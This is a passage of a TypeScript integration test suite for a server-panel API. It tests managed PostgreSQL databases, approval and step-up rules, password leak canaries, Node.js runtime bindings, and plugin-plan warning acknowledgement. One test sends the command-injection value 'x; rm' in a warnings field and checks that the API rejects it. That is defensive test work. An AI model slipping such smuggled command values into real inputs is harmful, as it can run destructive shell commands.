    const withRun = await api('get', `/database-instances/${instance.id}/databases`, viewer);
    expect(withRun.body.data[0].lastBackup).toMatchObject({ runId: expect.any(String) });
    expect(delivered.env.PPANEL_DB_PASSWORD).toBe(password2);

    // restore test of a managed target is isolated (scratch) only
    const runRow = await t.prisma.backupRun.findFirstOrThrow({
      where: { policyId: bp.body.data.policy.id },
    });
    expect(runRow.targets).toBeTruthy();

    // drop
    const wrong = await api('post', `/managed-databases/${dbId}/drop`, owner, { confirm: 'other' });
    expect(wrong.status).toBe(422);
    const dr = await api('post', `/managed-databases/${dbId}/drop`, owner, { confirm: 'shopdb' });
    expect(dr.status).toBe(202);
    await runAgent(s);
    const gone = await t.prisma.managedDatabase.findUniqueOrThrow({ where: { id: dbId } });
    expect(gone.status).toBe('dropped');
    const pol = await t.prisma.backupPolicy.findUniqueOrThrow({
      where: { id: bp.body.data.policy.id },
    });
    expect(pol.enabled).toBe(false);

    // canaries: neither password anywhere the API, jobs or audit expose
    const audits = await t.prisma.auditEvent.findMany();
    const jobs = await t.prisma.job.findMany();
    for (const pw of [password, password2]) {
      expect(seen.join('\n')).not.toContain(pw);
      expect(JSON.stringify(audits)).not.toContain(pw);
      expect(JSON.stringify(jobs.map((j) => [j.params, j.result, j.error]))).not.toContain(pw);
    }
    for (const a of [
      'database.create',
      'database.rotate',
      'database.drop',
      'database.backup_policy.create',
    ])
      expect(
        await t.prisma.auditEvent.count({ where: { action: a, result: 'success' } }),
        a,
      ).toBeGreaterThan(0);
    // uninstall refused while a live DB exists is covered below; here none remain → allowed
    const un = await plan('postgresql', { serverIds: [s], action: 'uninstall' });
    expect(un.status).toBe(201);
  });

  it('production: create needs step-up + approval by someone else; uninstall refused while DBs exist', async () => {
    const { s, instance } = await pgServer('production');
    const noSu = await api('post', `/database-instances/${instance.id}/databases`, owner, {
      name: 'erp',
    });
    expect(noSu.body.error.code).toBe('STEP_UP_REQUIRED');
    const c = await api(
      'post',
      `/database-instances/${instance.id}/databases`,
      owner,
      { name: 'erp' },
      { 'X-Step-Up': ownerStep },
    );
    expect(c.status).toBe(202);
    expect(c.body.data.operation).toMatchObject({ status: 'awaiting_approval', jobId: null });
    expect(await t.prisma.job.count({ where: { type: 'db.postgres.create' } })).toBe(0);
    const opId = c.body.data.operation.id;
    const self = await api(
      'post',
      `/database-operations/${opId}/approve`,
      owner,
      {},
      { 'X-Step-Up': ownerStep },
    );
    expect(self.body.error.code).toBe('SELF_APPROVAL_FORBIDDEN');
    const ok = await api(
      'post',
      `/database-operations/${opId}/approve`,
      admin,
      {},
      { 'X-Step-Up': adminStep },
    );
    expect(ok.status).toBe(200);
    expect(ok.body.data.status).toBe('queued');
    await runAgent(s);
    expect((await api('get', `/database-operations/${opId}`, viewer)).body.data.status).toBe(
      'succeeded',
    );
    const un = await plan('postgresql', { serverIds: [s], action: 'uninstall' });
    expect(un.status).toBe(409);
    expect(un.body.error.code).toBe('DATABASE_IN_USE');
    expect(seen.join('\n')).not.toContain(host(s).passwords[0]!);
  });
});

// ---------------------------------------------------------------- runtimes

describe('runtimes (§3)', () => {
  it('nodejs-app side by side; binding; RUNTIME_IN_USE; host-wide impact list', async () => {
    const s = await createServer();
    await install(s, 'nodejs-app', { versionId: '22.23.5' });
    await install(s, 'nodejs-app', { versionId: '20.20.2' });
    const inst = (await api('get', `/servers/${s}/plugins`, viewer)).body.data.installations;
    expect(inst.map((i: any) => [i.slot, i.state])).toEqual([
      ['20.20.2', 'installed'],
      ['22.23.5', 'installed'],
    ]);
    const app = uuidv7();
    await t.prisma.application.create({
      data: {
        id: app,
        serverId: s,
        name: 'web',
        kind: 'container',
        sourceFindingFingerprint: `fp-${app}`,
      },
    });
    const missing = await api('post', `/applications/${app}/runtime-binding`, owner, {
      runtime: 'node',
      version: '18.0.0',
      scope: 'app',
    });
    expect(missing.status).toBe(422);
    expect(
      (
        await api('post', `/applications/${app}/runtime-binding`, viewer, {
          runtime: 'node',
          version: '22.23.5',
          scope: 'app',
        })
      ).status,
    ).toBe(403);
    const b = await api('post', `/applications/${app}/runtime-binding`, owner, {
      runtime: 'node',
      version: '22.23.5',
      scope: 'app',
    });
    expect(b.status).toBe(200);
    expect(b.body.data).toMatchObject({ providedBy: { pluginId: 'nodejs-app' }, scope: 'app' });
    await heartbeat(s, {
      runtimes: {
        node: [
          { version: 'v18.19.1', path: '/usr/bin/node', scope: 'system' },
          { version: 'v22.23.5', path: '/opt/ppanel/runtimes/node/22.23.5/bin/node', scope: 'app' },
        ],
        php: [],
        python: [{ version: '3.12.3', path: '/usr/bin/python3' }],
        docker: null,
      },
    });
    const rt = await api('get', `/servers/${s}/runtimes`, viewer);
    expect(rt.status).toBe(200);
    expect(rt.body.data.bindings).toHaveLength(1);
    const appNode = rt.body.data.node.find((x: any) => x.scope === 'app');
    expect(appNode).toMatchObject({
      managedBy: 'nodejs-app',
      boundApplications: [{ id: app, name: 'web' }],
    });
    expect(rt.body.data.node.find((x: any) => x.scope === 'system').managedBy).toBeNull();
    // removing the bound runtime → 409; the unbound one is fine
    const rm = await plan('nodejs-app', {
      serverIds: [s],
      action: 'uninstall',
      versionId: '22.23.5',
    });
    expect(rm.status).toBe(409);
    expect(rm.body.error.code).toBe('RUNTIME_IN_USE');
    expect(rm.body.error.details.applications[0].name).toBe('web');
    const rm20 = await plan('nodejs-app', {
      serverIds: [s],
      action: 'uninstall',
      versionId: '20.20.2',
    });
    expect(rm20.status).toBe(201);
    // system binding through facts + host-wide change shows the impact list
    const sys = await api('post', `/applications/${app}/runtime-binding`, owner, {
      runtime: 'node',
      version: '18',
      scope: 'system',
    });
    expect(sys.status).toBe(200);
    const php = await plan('nodejs-system', { serverIds: [s] });
    expect(php.body.data.targets[0].impact).toEqual([
      expect.objectContaining({
        applicationId: app,
        name: 'web',
        binding: { runtime: 'node', version: '18', scope: 'system' },
      }),
    ]);
    expect(await t.prisma.auditEvent.count({ where: { action: 'runtime.binding.set' } })).toBe(2);
  });
});

// ---------------------------------------------------------------- lead additions

describe('warning acknowledgement + catalog attention + approver inbox', () => {
  it('execute with an unacknowledged warning → 422 RISK_NOT_ACKNOWLEDGED; acknowledged → 202', async () => {
    const s = await createServer();
    host(s).preflightFindings = [
      { code: 'SERVICE_EXISTS', severity: 'warning', message: 'fail2ban.service exists' },
    ];
    const c = await plan('fail2ban', { serverIds: [s] });
    await runAgent(s);
    const v = await getPlan(c.body.data.planId);
    expect(v.status).toBe('ready');
    expect(v.targets[0].preflight).toMatchObject({
      ok: true,
      findings: [{ code: 'SERVICE_EXISTS' }],
    });
    const no = await api('post', `/plugin-plans/${v.planId}/execute`, owner, {});
    expect(no.status).toBe(422);
    expect(no.body.error).toMatchObject({
      code: 'RISK_NOT_ACKNOWLEDGED',
      details: { missing: ['SERVICE_EXISTS'] },
    });
    const wrong = await api('post', `/plugin-plans/${v.planId}/execute`, owner, {
      acknowledgedWarnings: ['PUBLIC_BIND'],
    });
    expect(wrong.status).toBe(422);
    expect(await t.prisma.pluginOperation.count()).toBe(0);
    const bad = await api('post', `/plugin-plans/${v.planId}/execute`, owner, {
      acknowledgedWarnings: ['x; rm'],
    });
    expect(bad.status).toBe(422);
    const ok = await api('post', `/plugin-plans/${v.planId}/execute`, owner, {
      acknowledgedWarnings: ['SERVICE_EXISTS'],
    });
    expect(ok.status).toBe(202);
  });

  it('GET /plugins carries os + attentionOn; GET /plugins/:id lists open plans for approvers', async () => {
    const s = await createServer();
    host(s).installMode = 'verify_fail';
    await install(s, 'fail2ban');
    const l = await api('get', '/plugins?limit=100', viewer);
    const f2b = l.body.data.find((e: any) => e.id === 'fail2ban');
    expect(f2b.attentionOn).toBe(1);
    expect(f2b.os).toEqual([{ id: 'ubuntu', versions: ['24.04'], arch: ['amd64', 'arm64'] }]);
    expect(l.body.data.find((e: any) => e.id === 'nginx').os).toEqual([]);
    expect(l.body.data.find((e: any) => e.id === 'hostile')).toMatchObject({
      os: [],
      attentionOn: 0,
    });

    const p = await createServer('production');
    const c = await plan('postgresql', { serverIds: [p] });
    await runAgent(p);
    const asAdmin = await api('get', '/plugins/postgresql', admin);
    expect(asAdmin.body.data.plans).toEqual([
      expect.objectContaining({
        planId: c.body.data.planId,
        status: 'awaiting_approval',
        serverIds: [p],
        createdByLabel: 'Super Admin',
        allowedActions: ['approve'],
      }),
    ]);
    const asOwner = await api('get', '/plugins/postgresql', owner);
    expect(asOwner.body.data.plans[0].allowedActions).toEqual([]); // creator cannot approve
    expect((await api('get', '/plugins/fail2ban', admin)).body.data.plans).toEqual([]);
  });
});
